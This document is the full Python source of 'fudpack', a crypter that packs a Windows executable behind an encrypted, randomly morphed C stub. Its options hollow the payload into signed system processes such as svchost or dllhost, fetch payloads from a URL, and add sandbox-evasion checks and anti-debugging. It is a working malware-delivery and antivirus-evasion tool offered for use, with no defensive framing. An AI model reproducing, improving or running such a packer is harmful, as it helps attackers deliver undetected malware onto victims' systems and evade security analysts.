#!/usr/bin/env python3
"""
fudpack — local PE packer.

AES-256-GCM encrypt -> polymorphic stub morph -> mingw cross-compile -> overlay append.

    python fudpack.py payload.exe -o packed.exe
    python fudpack.py payload.exe -o packed.exe --technique drop --host none

Requires: Python 3.9+, `pip install cryptography`, and a mingw-w64 gcc on PATH.
"""

import argparse
import hashlib
import os
import random
import secrets
import shutil
import string
import struct
import subprocess
import sys
import tempfile
from pathlib import Path

try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except ImportError:
    sys.exit("missing dependency: pip install cryptography")

MAGIC = 0x4B43564E  # "NVCK"
TRAILER = struct.Struct("<32sII")

HOSTS = {
    "dllhost":   r"C:\Windows\System32\dllhost.exe",
    "svchost":   r"C:\Windows\System32\svchost.exe",
    "taskhost":  r"C:\Windows\System32\taskhostw.exe",
    "runtime":   r"C:\Windows\System32\RuntimeBroker.exe",
    "self":      "",
}

IDENT_TOKENS = [
    "{{F_SHA}}", "{{F_AES}}", "{{F_READ}}", "{{F_FETCH}}",
    "{{F_HOLLOW}}", "{{F_DROP}}", "{{F_ANTI}}", "{{F_RAND}}",
    "{{V_BUF}}", "{{V_LEN}}", "{{V_TMP}}", "{{V_PE}}",
]

JUNK = [
    '{ volatile DWORD j = (DWORD)GetTickCount(); if (j == 0xDEADBEEF) { OutputDebugStringA("s"); } }',
    '{ volatile int j = 1; while (j < 1) { j++; } }',
    '{ volatile BYTE j = (BYTE)(GetTickCount() & 0xFF); if (j > 0xFF) { ExitProcess(0); } }',
    '{ volatile UINT_PTR j = (UINT_PTR)&junkAnchor; (void)j; }',
    '{ volatile DWORD j = GetCurrentProcessId() ^ 0x5A5A5A5A; if (!j) { Sleep(1); } }',
    '{ volatile int j = 0; for (; j < 1; j++) { j += 0; } }',
]


def die(msg):
    print(f"error: {msg}", file=sys.stderr)
    sys.exit(1)


def check_pe(data):
    if len(data) < 0x40:
        die("file is too small to be a PE")
    if data[:2] != b"MZ":
        die("missing MZ signature")
    lfanew = struct.unpack_from("<I", data, 0x3C)[0]
    if lfanew <= 0 or lfanew + 4 > len(data):
        die("bad e_lfanew")
    if data[lfanew:lfanew + 4] != b"PE\0\0":
        die("missing PE signature")


def is_managed(data):
    """True when the PE declares a CLR runtime header (i.e. .NET)."""
    lfanew = struct.unpack_from("<I", data, 0x3C)[0]
    opt = lfanew + 24
    magic = struct.unpack_from("<H", data, opt)[0]
    dd = opt + (112 if magic == 0x20B else 96)
    if dd + 15 * 8 > len(data):
        return False
    rva, size = struct.unpack_from("<II", data, dd + 14 * 8)
    return rva != 0 and size != 0


def byte_array(b):
    return "{" + ",".join(f"0x{x:02X}" for x in b) + "}"


def rand_ident(rng):
    head = rng.choice(string.ascii_lowercase)
    body = "".join(rng.choice(string.ascii_letters + string.digits + "_") for _ in range(rng.randint(7, 15)))
    return head + body


def morph(src, key, nonce, tag, digest, args, rng):
    out = src

    for tok in IDENT_TOKENS:
        out = out.replace(tok, rand_ident(rng))

    for i in range(4):
        reps = 1 if args.obfuscation < 2 else rng.randint(1, 2)
        block = "\n    ".join(rng.choice(JUNK) for _ in range(reps))
        out = out.replace(f"{{{{JUNK{i + 1}}}}}", block)

    host = HOSTS[args.host]
    out = out.replace("{{HOST}}", host.replace("\\", "\\\\"))
    out = out.replace("{{KEY}}", byte_array(key))
    out = out.replace("{{NONCE}}", byte_array(nonce))
    out = out.replace("{{TAG}}", byte_array(tag))
    out = out.replace("{{SHA}}", byte_array(digest))
    out = out.replace("{{URL}}", args.url)
    out = out.replace("{{MODE_APPEND}}", "1" if args.mode == "append" else "0")
    out = out.replace("{{TECH}}", "1" if args.technique == "hollow" else "0")
    out = out.replace("{{ANTI}}", "1" if not args.no_anti else "0")
    out = out.replace("{{ANTIDBG}}", "0" if args.no_antidebug else "1")
    out = out.replace("{{MIN_UPTIME}}", f"{rng.randint(45000, 135000)}ULL")
    out = out.replace("{{MIN_RAM}}", f"{(1 << 30) + rng.randint(0, 1 << 30)}ULL")
    out = out.replace("{{MIN_CPU}}", "2")
    out = out.replace("{{SLEEP}}", str(rng.randint(60000, 180000)))

    if "{{" in out:
        idx = out.index("{{")
        die(f"unreplaced token near: {out[idx:idx + 40]}")
    return out


def compiler():
    for name in ("x86_64-w64-mingw32-gcc", "x86_64-w64-mingw32-gcc.exe"):
        if shutil.which(name):
            return name
    die("mingw-w64 gcc not found on PATH (need x86_64-w64-mingw32-gcc)")


def main():
    p = argparse.ArgumentParser(description="Pack a Windows PE behind an encrypted polymorphic stub.")
    p.add_argument("payload")
    p.add_argument("-o", "--out", required=True)
    p.add_argument("--mode", choices=("append", "download"), default="append")
    p.add_argument("--url", default="", help="payload URL for --mode download")
    p.add_argument("--technique", choices=("hollow", "drop"), default="hollow")
    p.add_argument("--host", choices=sorted(HOSTS), default="dllhost",
                   help="signed process to hollow into (default: dllhost)")
    p.add_argument("--obfuscation", type=int, choices=(0, 1, 2, 3), default=2)
    p.add_argument("--seed", default=None, help="reproduce a previous build")
    p.add_argument("--no-anti", action="store_true", help="disable the sandbox gate")
    p.add_argument("--no-antidebug", action="store_true")
    p.add_argument("--console", action="store_true", help="keep a console for debugging")
    p.add_argument("--no-encrypt", action="store_true")
    args = p.parse_args()

    if args.mode == "download" and not args.url.startswith("http"):
        die("--mode download needs --url")
    if args.technique == "drop":
        args.host = "self"

    payload = Path(args.payload).read_bytes()
    check_pe(payload)

    if is_managed(payload):
        print("note: payload is .NET — if the hollow run misbehaves, retry with --technique drop")

    seed = args.seed or secrets.token_hex(8)
    rng = random.Random(int(hashlib.sha256(seed.encode()).hexdigest()[:16], 16))

    digest = hashlib.sha256(payload).digest()
    key = secrets.token_bytes(32)
    nonce = secrets.token_bytes(12)

    if args.no_encrypt:
        sealed, tag = payload, b"\0" * 16
    else:
        blob = AESGCM(key).encrypt(nonce, payload, None)
        sealed, tag = blob[:-16], blob[-16:]

    stub_src = Path(__file__).with_name("stub.c").read_text()
    source = morph(stub_src, key, nonce, tag, digest, args, rng)

    gcc = compiler()
    with tempfile.TemporaryDirectory() as tmp:
        src = Path(tmp) / "stub.c"
        exe = Path(tmp) / "out.exe"
        src.write_text(source)

        cmd = [gcc, "-O2", "-s", "-std=c99", "-o", str(exe), str(src),
               "-lbcrypt", "-lwinhttp", "-ladvapi32"]
        cmd.insert(1, "-mconsole" if args.console else "-mwindows")
        if args.console:
            cmd.insert(1, "-DSTUB_CONSOLE")

        res = subprocess.run(cmd, capture_output=True, text=True)
        if res.returncode != 0:
            print(res.stderr[-2000:], file=sys.stderr)
            die("compile failed")
        if not exe.exists():
            die("compiler produced no output")
        stub = exe.read_bytes()

    if args.mode == "append":
        out = stub + sealed + TRAILER.pack(digest, len(sealed), MAGIC)
    else:
        out = stub

    Path(args.out).write_bytes(out)
    print(f"wrote      {args.out}")
    print(f"size       {len(out):,} bytes")
    print(f"sha256     {hashlib.sha256(out).hexdigest()}")
    print(f"seed       {seed}")
    print(f"technique  {args.technique}" + (f" -> {HOSTS[args.host] or 'self'}" if args.technique == 'hollow' else ""))
    print(f"mode       {args.mode}")


if __name__ == "__main__":
    main()
